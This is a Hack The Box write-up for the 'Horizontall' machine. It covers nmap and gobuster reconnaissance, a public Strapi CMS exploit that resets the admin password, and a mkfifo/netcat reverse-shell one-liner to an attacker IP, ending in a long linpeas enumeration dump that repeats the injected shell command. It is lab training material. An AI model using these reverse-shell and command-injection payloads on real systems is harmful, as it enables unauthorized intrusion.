# AutoRecon

```bash
# Nmap 7.92 scan initiated Sun Oct 31 20:01:17 2021 as: nmap -vv --reason -Pn -T4 -sV -sC --version-all -A --osscan-guess -p- -oN /home/user/Desktop/HTB/boxes/results/10.10.11.105/scans/_full_tcp_nmap.txt -oX /home/user/Desktop/HTB/boxes/results/10.10.11.105/scans/xml/_full_tcp_nmap.xml 10.10.11.105
adjust_timeouts2: packet supposedly had rtt of -69887 microseconds.  Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -69887 microseconds.  Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -61053 microseconds.  Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -61053 microseconds.  Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -92595 microseconds.  Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -92595 microseconds.  Ignoring time.
Nmap scan report for 10.10.11.105
Host is up, received user-set (0.035s latency).
Scanned at 2021-10-31 20:01:18 CET for 187s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 ee:77:41:43:d4:82:bd:3e:6e:6e:50:cd:ff:6b:0d:d5 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDL2qJTqj1aoxBGb8yWIN4UJwFs4/UgDEutp3aiL2/6yV2iE78YjGzfU74VKlTRvJZWBwDmIOosOBNl9nfmEzXerD0g5lD5SporBx06eWX/XP2sQSEKbsqkr7Qb4ncvU8CvDR6yGHxmBT8WGgaQsA2ViVjiqAdlUDmLoT2qA3GeLBQgS41e+TysTpzWlY7z/rf/u0uj/C3kbixSB/upkWoqGyorDtFoaGGvWet/q7j5Tq061MaR6cM2CrYcQxxnPy4LqFE3MouLklBXfmNovryI0qVFMki7Cc3hfXz6BmKppCzMUPs8VgtNgdcGywIU/Nq1aiGQfATneqDD2GBXLjzV
|   256 3a:d5:89:d5:da:95:59:d9:df:01:68:37:ca:d5:10:b0 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBIyw6WbPVzY28EbBOZ4zWcikpu/CPcklbTUwvrPou4dCG4koataOo/RDg4MJuQP+sR937/ugmINBJNsYC8F7jN0=
|   256 4a:00:04:b4:9d:29:e7:af:37:16:1b:4f:80:2d:98:94 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJqmDVbv9RjhlUzOMmw3SrGPaiDBgdZ9QZ2cKM49jzYB
80/tcp open  http    syn-ack ttl 63 nginx 1.14.0 (Ubuntu)
|_http-title: Did not follow redirect to http://horizontall.htb
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.14.0 (Ubuntu)
Aggressive OS guesses: Linux 4.15 - 5.6 (95%), Linux 5.3 - 5.4 (95%), Linux 2.6.32 (95%), Linux 5.0 - 5.3 (95%), Linux 3.1 (95%), Linux 3.2 (95%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (94%), ASUS RT-N56U WAP (Linux 3.4) (93%), Linux 3.16 (93%), Linux 5.0 - 5.4 (93%)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=10/31%OT=22%CT=1%CU=38252%PV=Y%DS=2%DC=T%G=Y%TM=617EE8
OS:B9%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=109%TI=Z%CI=Z%II=I%TS=A)OP
OS:S(O1=M54DST11NW7%O2=M54DST11NW7%O3=M54DNNT11NW7%O4=M54DST11NW7%O5=M54DST
OS:11NW7%O6=M54DST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)EC
OS:N(R=Y%DF=Y%T=40%W=FAF0%O=M54DNNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=
OS:AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(
OS:R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%
OS:F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N
OS:%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%C
OS:D=S)

Uptime guess: 22.704 days (since Sat Oct  9 04:11:12 2021)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=258 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 199/tcp)
HOP RTT      ADDRESS
1   34.74 ms 10.10.14.1
2   35.10 ms 10.10.11.105

Read data files from: /usr/bin/../share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Oct 31 20:04:25 2021 -- 1 IP address (1 host up) scanned in 188.62 seconds
```

22 & 80 open.

When we check out port 80 there is nothing showing on the webserver.
Gobuster is giving errors on re-directs, there must be something like a subdomain.

# Gobuster

```bash
gobuster vhost --url  http://horizontall.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -t 150
```

Found 

http://api-prod.horizontall.htb

run this on gobuster gives us:

/users 
/reviews
/admin

# Exploit 1
Inspecting the /adimin page gave us the version of strapi. 
found this exploit: 

[Offensive Security's Exploit Database Archive](https://www.exploit-db.com/exploits/50239)

![yey](https://s3-us-west-2.amazonaws.com/secure.notion-static.com/42218834-2165-4050-9f77-7ca63152b5bb/2021-11-05_12-37.png)

```bash
❯ python3 strapiexpl.py http://api-prod.horizontall.htb  ─╯
[+] Checking Strapi CMS Version running
[+] Seems like the exploit will work!!!
[+] Executing exploit

[+] Password reset was successfully
[+] Your email is: admin@horizontall.htb
[+] Your new credentials are: admin:SuperStrongPassword1
[+] Your authenticated JSON Web Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MywiaXNBZG1pbiI6dHJ1ZSwiaWF0IjoxNjM2MTEwMTg2LCJleHAiOjE2Mzg3MDIxODZ9.4C_OTsrRO7FvTwXlc8_1IBPsoNdlWCxNsW2U_WOOMEc
```

next get a listener running:

```bash
nc -lvp 4445
```

trigger reverse shell:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f
```

Victim machine:

```bash
[+] Triggering Remote code executin
[*] Rember this is a blind RCE don't expect to see output
<html>
<head><title>504 Gateway Time-out</title></head>
<body bgcolor="white">
<center><h1>504 Gateway Time-out</h1></center>
<hr><center>nginx/1.14.0 (Ubuntu)</center>
</body>
</html>
```

on our attack machine with the listener we will see:

```bash
nc -lvp 4445                                                                                                               ─╯
listening on [any] 4445 ...
connect to [10.10.14.15] from horizontall.htb [10.10.11.105] 43402
/bin/sh: 0: can't access tty; job control turned off
```

Import tty:

```bash
$ python -c 'import pty; pty.spawn("/bin/bash")'
strapi@horizontall:~/myapi$ ls
ls
api     extensions   node_modules       pip        svr1_to_svr2
build   favicon.ico  package.json       public
config  linpeas.sh   package-lock.json  README.md
```

User.txt

```bash
cat /home/user/developer/user/txt
```

# Enumeration with linpeas.sh

linpeas - a part of it as my connection was problematic..

```bash
linpeas v2.3.8 by carlospolop

ADVISORY: linpeas should be used for authorized penetration testing and/or educational purposes only. Any misuse of this software will not be the responsibility of the author or of any other collaborator. Use it at your own networks and/or with the network owner's permission.

Linux Privesc Checklist: https://book.hacktricks.xyz/linux-unix/linux-privilege-escalation-checklist
 LEGEND:
  RED/YELLOW: 99% a PE vector
  RED: You must take a look at it
  LightCyan: Users with console
  Blue: Users without console & mounted devs
  Green: Common things (users, groups, SUID/SGID, mounts, .sh scripts, cronjobs) 
  LightMangeta: Your username

====================================( Basic information )=====================================
OS: Linux version 4.15.0-154-generic (buildd@lcy01-amd64-011) (gcc version 7.5.0 (Ubuntu 7.5.0-3ubuntu1~18.04)) #161-Ubuntu SMP Fri Jul 30 13:04:17 UTC 2021
User & Groups: uid=1001(strapi) gid=1001(strapi) groups=1001(strapi)
Hostname: horizontall
Writable folder: /dev/shm
[+] /bin/ping is available for network discovery (linpeas can discover hosts, learn more with -h)
[+] /bin/nc is available for network discover & port scanning (linpeas can discover hosts and scan ports, learn more with -h)

====================================( System Information )====================================
[+] Operative system
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#kernel-exploits
Linux version 4.15.0-154-generic (buildd@lcy01-amd64-011) (gcc version 7.5.0 (Ubuntu 7.5.0-3ubuntu1~18.04)) #161-Ubuntu SMP Fri Jul 30 13:04:17 UTC 2021
Distributor ID:	Ubuntu
Description:	Ubuntu 18.04.5 LTS
Release:	18.04
Codename:	bionic

[+] Sudo version
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#sudo-version
Sudo version 1.8.21p2

[+] PATH
[i] Any writable folder in original PATH? (a new completed path will be exported)
linpeas.sh: line 625: /bin/sed: Argument list too long
linpeas.sh: line 626: /bin/sed: Argument list too long

[+] Date
Thu Nov  4 16:24:50 UTC 2021

[+] System stats
Filesystem                         Size  Used Avail Use% Mounted on
udev                               953M     0  953M   0% /dev
tmpfs                              198M  9.8M  188M   5% /run
/dev/mapper/ubuntu--vg-ubuntu--lv  4.9G  4.2G  490M  90% /
tmpfs                              986M     0  986M   0% /dev/shm
tmpfs                              5.0M     0  5.0M   0% /run/lock
tmpfs                              986M     0  986M   0% /sys/fs/cgroup
/dev/sda2                          976M  151M  759M  17% /boot
tmpfs                              198M     0  198M   0% /run/user/1001
tmpfs                              198M     0  198M   0% /run/user/0
              total        used        free      shared  buff/cache   available
Mem:        2017448      687016      326708       12424     1003724     1130404
Swap:       2097148         524     2096624

[+] Environment
[i] Any private information inside environment variables?
npm_config_save_dev=
NODE_APP_INSTANCE=0
npm_config_shrinkwrap=true
npm_config_init_license=ISC
exec_interpreter=node
npm_config_save=true
npm_config_node_gyp=/usr/lib/node_modules/npm/node_modules/node-gyp/bin/node-gyp.js
args=start
axm_actions=
npm_package_dependencies_strapi_plugin_users_permissions=3.0.0-beta.17.4
namespace=default
PM2_INTERACTOR_PROCESSING=true
npm_config_link=
npm_package_engines_npm=>=6.0.0
npm_config_timing=
pm_id=0
npm_execpath=/usr/lib/node_modules/npm/bin/npm-cli.js
kill_retry_time=100
npm_config_user=
LANG=en_US.UTF-8
npm_config_bin_links=true
npm_config_proxy=
npm_config_node_options=
pmx=false
npm_config_only=
axm_dynamic=[object Object]
INVOCATION_ID=9201ec38e217410db96a46f001c7125a
npm_config_description=true
npm_config_ignore_prepublish=
npm_config_editor=vi
npm_config_tag=latest
npm_config_global=
km_link=false
npm_config_commit_hooks=true
npm_config_browser=
npm_config_if_present=
npm_config_local_address=
npm_config_versions=
merge_logs=true
npm_config_access=
PM2_HOME=/opt/strapi/.pm2
npm_config_script_shell=
npm_package_scripts_start=strapi start
npm_config_optional=true
watch=false
npm_config_user_agent=npm/6.14.14 node/v12.22.5 linux x64
npm_config_init_version=1.0.0
npm_config_preid=
npm_config_registry=https://registry.npmjs.org/
npm_config_init_module=/opt/strapi/.npm-init.js
npm_package_dependencies_strapi_ admin=3.0.0-beta.17.4
npm_config_sso_poll_frequency=500
npm_config_strict_ssl=true
npm_config_loglevel=notice
npm_config_sso_type=oauth
npm_config_save_exact=
npm_config_fund=true
npm_config_production=
XDG_SESSION_ID=c1
unique_id=15111d79-a675-4b8d-9d91-32a60a99dcf8
instances=1
USER=strapi
npm_package_license=MIT
npm_config_allow_same_version=
npm_config_userconfig=/opt/strapi/.npmrc
npm_lifecycle_event=strapi
npm_config_before=
npm_config_depth=Infinity
instance_var=NODE_APP_INSTANCE
npm_config_searchexclude=
npm_config_umask=0002
npm_config_onload_script=
npm_package_dependencies_strapi_utils=3.0.0-beta.17.4
windowsHide=true
npm_config_shell=/bin/sh
restart_time=0
npm_package_description=A Strapi application
npm_config_logs_max=10
status=launching
autorestart=true
pm_uptime=1635958145587
npm_config_searchlimit=20
npm_config_cidr=
npm_config_node_version=12.22.5
npm_config_searchopts=
npm_config_unicode=true
HOME=/opt/strapi
npm_config_group=1001
npm_config_cache_min=10
npm_config_cache=/opt/strapi/.npm
npm_config_save_optional=
JOURNAL_STREAM=9:27775
npm_package_dependencies_strapi_hook_knex=3.0.0-beta.17.4
npm_config_init_author_name=
npm_config_format_package_lock=true
npm_config_always_auth=
npm_config_argv={"remain":["install","documentation && $(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f)"],"cooked":["run","strapi","--","install","documentation && $(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f)"],"original":["run","strapi","--","install","documentation && $(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f)"]}
npm_package_scripts_develop=strapi develop
npm_package_scripts_build=strapi build
npm_config_progress=true
PM2_USAGE=CLI
npm_config_scripts_prepend_node_path=warn-only
npm_config_ca=
npm_config_package_lock_only=
pm_out_log_path=/opt/strapi/.pm2/logs/myapi-out.log
HISTFILE=/dev/null
npm_config_init_author_url=
npm_config_cache_max=Infinity
npm_config_noproxy=
npm_package_dependencies_strapi_plugin_upload=3.0.0-beta.17.4
npm_config_audit_level=low
env=[object Object]
treekill=true
npm_config_cache_lock_wait=10000
npm_config_send_metrics=
npm_config_cert=
name=myapi
automation=false
npm_config_prefer_online=
npm_config_global_style=
npm_config_tag_version_prefix=v
npm_config_otp=
axm_options=[object Object]
npm_config_ignore_scripts=
npm_package_dependencies_strapi_plugin_content_type_builder=3.0.0-beta.17.4
npm_config_dry_run=
npm_config_usage=
npm_config_parseable=
npm_config_metrics_registry=https://registry.npmjs.org/
npm_package_dependencies_mysql=latest
npm_config_globalconfig=/usr/etc/npmrc
npm_config_cache_lock_retries=10
username=strapi
npm_config_cafile=
npm_config_fetch_retry_mintimeout=10000
MAIL=/var/mail/strapi
npm_config_ham_it_up=
npm_config_version=
npm_lifecycle_script=strapi "install" "documentation && $(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f)"
unstable_restarts=0
npm_config_git=git
npm_config_legacy_bundling=
npm_config_viewer=man
INIT_CWD=/opt/strapi/myapi
SHELL=/bin/sh
npm_config_git_tag_version=true
npm_config_update_notifier=true
npm_config_https_proxy=
npm_config_save_prod=
vizion=true
npm_config_fetch_retry_maxtimeout=60000
npm_config_sign_git_commit=
npm_config_sign_git_tag=
npm_config_long=
npm_package_private=true
npm_config_message=%s
npm_config_key=
pm_err_log_path=/opt/strapi/.pm2/logs/myapi-error.log
filter_env=
pm_exec_path=/usr/bin/strapi
npm_package_dependencies_strapi_plugin_content_manager=3.0.0-beta.17.4
npm_package_engines_node=>=10.0.0
npm_config_rebuild_bundle=true
SHLVL=2
npm_config_fetch_retry_factor=10
npm_config_prefer_offline=
npm_package_dependencies_strapi_plugin_email=3.0.0-beta.17.4
npm_config_prefix=/usr
npm_node_execpath=/usr/bin/node
npm_config_also=
npm_config_maxsockets=50
axm_monitor=[object Object]
npm_config_init_author_email=
npm_config_fetch_retries=2
npm_package_author_name=A Strapi developer
npm_config_json=
npm_package_version=0.1.0
npm_package_dependencies_knex=latest
LOGNAME=strapi
XDG_RUNTIME_DIR=/run/user/1001
npm_config_save_bundle=
npm_config_tmp=/tmp
vizion_running=false
npm_config_rollback=true
npm_config_globalignorefile=/usr/etc/npmignore
npm_package_dependencies_strapi=3.0.0-beta.17.4
node_args=
npm_package_strapi_uuid=a55da3bd-9693-4a08-9279-f9df57fd1817
pm_cwd=/opt/strapi/myapi
npm_config_offline=
npm_config_read_only=
PATH=/usr/lib/node_modules/npm/node_modules/npm-lifecycle/node-gyp-bin:/opt/strapi/myapi/node_modules/.bin:/opt/strapi/myapi/node_modules/.bin:/opt/strapi/node_modules/.bin:/opt/node_modules/.bin:/node_modules/.bin:/usr/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
npm_config_engine_strict=
npm_config_searchstaleness=900
npm_config_save_prefix=^
npm_config_color=true
npm_package_dependencies_strapi_hook_bookshelf=3.0.0-beta.17.4
npm_config_scope=
npm_config_unsafe_perm=true
exec_mode=fork_mode
NODE=/usr/bin/node
npm_config_audit=true
HISTSIZE=0
npm_package_readmeFilename=README.md
HISTFILESIZE=0
npm_config_heading=npm
npm_config_auth_type=legacy
npm_package_name=myapi
npm_package_scripts_strapi=strapi "install" "documentation && $(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.15 4445  >/tmp/f)"
npm_config_force=
npm_config_dev=
created_at=1635958145587
npm_config_cache_lock_stale=60000
npm_config_package_lock=true
pm_pid_path=/opt/strapi/.pm2/pids/myapi-0.pid
_=/usr/bin/env

[+] Looking for Signature verification failed in dmseg
 Not Found

[+] selinux enabled? .............. sestatus Not Found
[+] Printer? ...................... lpstat Not Found
[+] Is this a container? .......... No
[+] Is ASLR enabled? .............. Yes

=========================================( Devices )==========================================
[+] Any sd* disk in /dev? (limit 20)
sda
sda1
sda2
sda3

[+] Unmounted file-system?
[i] Check if you can mount umounted devices
linpeas.sh: line 695: /bin/sed: Argument list too long

====================================( Available Software )====================================
[+] Useful software
/bin/nc
/bin/netcat
/usr/bin/wget
/usr/bin/curl
/bin/ping
/usr/bin/gcc
/usr/bin/g++
/usr/bin/make
/usr/bin/base64
/usr/bin/python
/usr/bin/python2
/usr/bin/python3
/usr/bin/python2.7
/usr/bin/python3.6
/usr/bin/perl
/usr/bin/php
/usr/bin/sudo

[+] Compilers Installed
ii  g++                                    4:7.4.0-1ubuntu2.3                              amd64        GNU C++ compiler
ii  g++-7                                  7.5.0-3ubuntu1~18.04                            amd64        GNU C++ compiler
ii  gcc                                    4:7.4.0-1ubuntu2.3                              amd64        GNU C compiler
ii  gcc-7                                  7.5.0-3ubuntu1~18.04                            amd64        GNU C compiler
/usr/bin/gcc
/usr/bin/g++

================================( Processes, Cron & Services )================================
[+] Cleaned processes
[i] Check weird & unexpected proceses run by root: https://book.hacktricks.xyz/linux-unix/privilege-escalation#processes
linpeas.sh: line 736: /bin/sed: Argument list too long

[+] Binary processes permissions
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#processes
linpeas.sh: line 742: /bin/sed: Argument list too long

[+] Cron jobs
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#scheduled-jobs
linpeas.sh: line 757: /bin/sed: Argument list too long
-rw-r--r-- 1 root root  722 Nov 16  2017 /etc/crontab

/etc/cron.d:
total 24
drwxr-xr-x  2 root root 4096 Aug  3 21:16 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rw-r--r--  1 root root  589 Jan 14  2020 mdadm
-rw-r--r--  1 root root  712 Jan 17  2018 php
-rw-r--r--  1 root root  102 Nov 16  2017 .placeholder
-rw-r--r--  1 root root  191 Aug  6  2020 popularity-contest

/etc/cron.daily:
total 60
drwxr-xr-x  2 root root 4096 Aug  3 21:17 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rwxr-xr-x  1 root root  539 Jul 16  2019 apache2
-rwxr-xr-x  1 root root  376 Nov 11  2019 apport
-rwxr-xr-x  1 root root 1478 Apr 20  2018 apt-compat
-rwxr-xr-x  1 root root  355 Dec 29  2017 bsdmainutils
-rwxr-xr-x  1 root root 1176 Nov  2  2017 dpkg
-rwxr-xr-x  1 root root  372 Aug 21  2017 logrotate
-rwxr-xr-x  1 root root 1065 Apr  7  2018 man-db
-rwxr-xr-x  1 root root  539 Jan 14  2020 mdadm
-rwxr-xr-x  1 root root  538 Mar  1  2018 mlocate
-rwxr-xr-x  1 root root  249 Jan 25  2018 passwd
-rw-r--r--  1 root root  102 Nov 16  2017 .placeholder
-rwxr-xr-x  1 root root 3477 Feb 21  2018 popularity-contest
-rwxr-xr-x  1 root root  214 Nov 12  2018 update-notifier-common

/etc/cron.hourly:
total 12
drwxr-xr-x  2 root root 4096 Aug  6  2020 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rw-r--r--  1 root root  102 Nov 16  2017 .placeholder

/etc/cron.monthly:
total 12
drwxr-xr-x  2 root root 4096 Aug  6  2020 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rw-r--r--  1 root root  102 Nov 16  2017 .placeholder

/etc/cron.weekly:
total 20
drwxr-xr-x  2 root root 4096 Aug  3 21:16 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rwxr-xr-x  1 root root  723 Apr  7  2018 man-db
-rw-r--r--  1 root root  102 Nov 16  2017 .placeholder
-rwxr-xr-x  1 root root  211 Nov 12  2018 update-notifier-common
linpeas.sh: line 759: /bin/sed: Argument list too long

[+] Services
[i] Search for outdated versions
 [ - ]  acpid
 [ + ]  apache-htcacheclean
 [ - ]  apache2
 [ + ]  apparmor
 [ + ]  apport
 [ + ]  atd
 [ - ]  console-setup.sh
 [ + ]  cron
 [ - ]  cryptdisks
 [ - ]  cryptdisks-early
 [ + ]  dbus
 [ + ]  ebtables
 [ + ]  grub-common
 [ - ]  hwclock.sh
 [ + ]  irqbalance
 [ + ]  iscsid
 [ - ]  keyboard-setup.sh
 [ + ]  kmod
 [ - ]  lvm2
 [ + ]  lvm2-lvmetad
 [ + ]  lvm2-lvmpolld
 [ + ]  lxcfs
 [ - ]  mdadm
 [ - ]  mdadm-waitidle
 [ + ]  mysql
 [ + ]  networking
 [ + ]  nginx
 [ - ]  open-iscsi
 [ + ]  open-vm-tools
 [ - ]  plymouth
 [ - ]  plymouth-log
 [ + ]  procps
 [ - ]  rsync
 [ + ]  rsyslog
 [ - ]  screen-cleanup
 [ + ]  ssh
 [ + ]  udev
 [ - ]  uuidd

===================================( Network Information )====================================
[+] Hostname, hosts and DNS
horizontall
127.0.0.1 localhost
127.0.1.1 horizontall
::1     ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
nameserver 1.1.1.1

[+] Content of /etc/inetd.conf & /etc/xinetd.conf
/etc/inetd.conf Not Found

[+] Networks and neighbours
# symbolic names for networks, see networks(5) for more information
link-local 169.254.0.0
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.10.11.105  netmask 255.255.254.0  broadcast 10.10.11.255
        inet6 fe80::250:56ff:feb9:4651  prefixlen 64  scopeid 0x20<link>
        ether 00:50:56:b9:46:51  txqueuelen 1000  (Ethernet)
        RX packets 1113072  bytes 180680401 (180.6 MB)
        RX errors 0  dropped 325  overruns 0  frame 0
        TX packets 927632  bytes 292019955 (292.0 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 532367  bytes 90704563 (90.7 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 532367  bytes 90704563 (90.7 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
default         10.10.10.2      0.0.0.0         UG    0      0        0 eth0
10.10.10.0      0.0.0.0         255.255.254.0   U     0      0        0 eth0

[+] Iptables rules
iptables rules Not Found

[+] Active Ports
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#internal-open-ports
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:1337          0.0.0.0:*               LISTEN      1814/node /usr/bin/ 
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -                   
tcp        0      0 10.10.11.105:45276      10.10.14.15:9001        ESTABLISHED 62366/nc            
tcp        0      0 10.10.11.105:43342      10.10.14.15:4445        CLOSE_WAIT  63285/nc            
tcp        0      0 127.0.0.1:39986         127.0.0.1:1337          TIME_WAIT   -                   
tcp        0      0 10.10.11.105:45310      10.10.14.15:9001        ESTABLISHED 62715/nc            
tcp        0      0 10.10.11.105:50828      10.10.14.8:9001         ESTABLISHED 9337/nc             
tcp        0      0 127.0.0.1:3306          127.0.0.1:40246         TIME_WAIT   -                   
tcp        0      0 10.10.11.105:45264      10.10.14.15:9001        ESTABLISHED 61961/nc            
tcp        0      0 10.10.11.105:45258      10.10.14.15:9001        ESTABLISHED 61834/nc            
tcp        0      0 10.10.11.105:50804      10.10.14.8:9001         ESTABLISHED 8448/nc             
tcp        0      0 10.10.11.105:45320      10.10.14.15:9001        ESTABLISHED 62940/nc            
tcp        0    468 10.10.11.105:43360      10.10.14.15:4445        ESTABLISHED 63400/nc            
tcp        0      0 10.10.11.105:50816      10.10.14.8:9001         ESTABLISHED 8601/nc             
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
tcp6       0      0 :::80                   :::*                    LISTEN      -                   
udp        0      0 10.10.11.105:51912      1.1.1.1:53              ESTABLISHED -                   

[+] Can I sniff with tcpdump?
No

====================================( Users Information )=====================================
[+] My user
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#groups
uid=1001(strapi) gid=1001(strapi) groups=1001(strapi)

[+] Do I have PGP keys?

[+] Clipboard or highlighted text?
xsel and xclip Not Found

[+] Testing 'sudo -l' without password & /etc/sudoers
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#commands-with-sudo-and-suid-commands

[+] Checking /etc/doas.conf
/etc/doas.conf Not Found

[+] Checking Pkexec policy

[Configuration]
AdminIdentities=unix-user:0
[Configuration]
AdminIdentities=unix-group:sudo;unix-group:admin

[+] Do not forget to test 'su' as any other user with shell: without password and with their names as password (I can't do it...)
[+] Do not forget to execute 'sudo -l' without password or with valid password (if you know it)!!

[+] Superusers
root:x:0:0:root:/root:/bin/bash

[+] Users with console
developer:x:1000:1000:hackthebox:/home/developer:/bin/bash
root:x:0:0:root:/root:/bin/bash
strapi:x:1001:1001::/opt/strapi:/bin/sh

[+] All users & groups
uid=0(root) gid=0(root) groups=0(root)
uid=1000(developer) gid=1000(developer) groups=1000(developer)
uid=1001(strapi) gid=1001(strapi) groups=1001(strapi)
uid=100(systemd-network) gid=102(systemd-network) groups=102(systemd-network)
uid=101(systemd-resolve) gid=103(systemd-resolve) groups=103(systemd-resolve)
uid=102(syslog) gid=106(syslog) groups=106(syslog),4(adm)
uid=103(messagebus) gid=107(messagebus) groups=107(messagebus)
uid=104(_apt) gid=65534(nogroup) groups=65534(nogroup)
uid=105(lxd) gid=65534(nogroup) groups=65534(nogroup)
uid=106(uuidd) gid=110(uuidd) groups=110(uuidd)
uid=107(dnsmasq) gid=65534(nogroup) groups=65534(nogroup)
uid=108(landscape) gid=112(landscape) groups=112(landscape)
uid=109(pollinate) gid=1(daemon) groups=1(daemon)
uid=10(uucp) gid=10(uucp) groups=10(uucp)
uid=110(sshd) gid=65534(nogroup) groups=65534(nogroup)
uid=111(mysql) gid=113(mysql) groups=113(mysql)
uid=13(proxy) gid=13(proxy) groups=13(proxy)
uid=1(daemon) gid=1(daemon) groups=1(daemon)
uid=2(bin) gid=2(bin) groups=2(bin)
uid=33(www-data) gid=33(www-data) groups=33(www-data)
uid=34(backup) gid=34(backup) groups=34(backup)
uid=38(list) gid=38(list) groups=38(list)
uid=39(irc) gid=39(irc) groups=39(irc)
uid=3(sys) gid=3(sys) groups=3(sys)
uid=41(gnats) gid=41(gnats) groups=41(gnats)
uid=4(sync) gid=65534(nogroup) groups=65534(nogroup)
uid=5(games) gid=60(games) groups=60(games)
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
uid=6(man) gid=12(man) groups=12(man)
uid=7(lp) gid=7(lp) groups=7(lp)
uid=8(mail) gid=8(mail) groups=8(mail)
uid=9(news) gid=9(news) groups=9(news)

[+] Login now
 16:25:03 up 23:36,  0 users,  load average: 0.07, 0.02, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT

[+] Last logons
reboot   system boot  4.15.0-143-gener Wed May 26 12:40 - 12:43  (00:02)
develope pts/0        192.168.1.15     Tue May 25 18:48 - 00:17  (05:29)
develope tty1                          Tue May 25 18:16 - down   (06:02)
reboot   system boot  4.15.0-143-gener Tue May 25 19:14 - 00:18  (05:03)
develope tty1                          Tue May 25 12:34 - crash  (06:39)
reboot   system boot  4.15.0-143-gener Tue May 25 13:06 - 00:18  (11:11)
develope tty1                          Tue May 25 11:45 - crash  (01:20)
reboot   system boot  4.15.0-143-gener Tue May 25 11:43 - 00:18  (12:34)

wtmp begins Tue May 25 11:43:12 2021

[+] Last time logon each user
Username         Port     From             Latest
root             pts/0    10.10.14.6       Mon Aug 23 11:27:49 +0000 2021
developer        pts/0    192.168.1.15     Fri Jun  4 11:22:58 +0000 2021
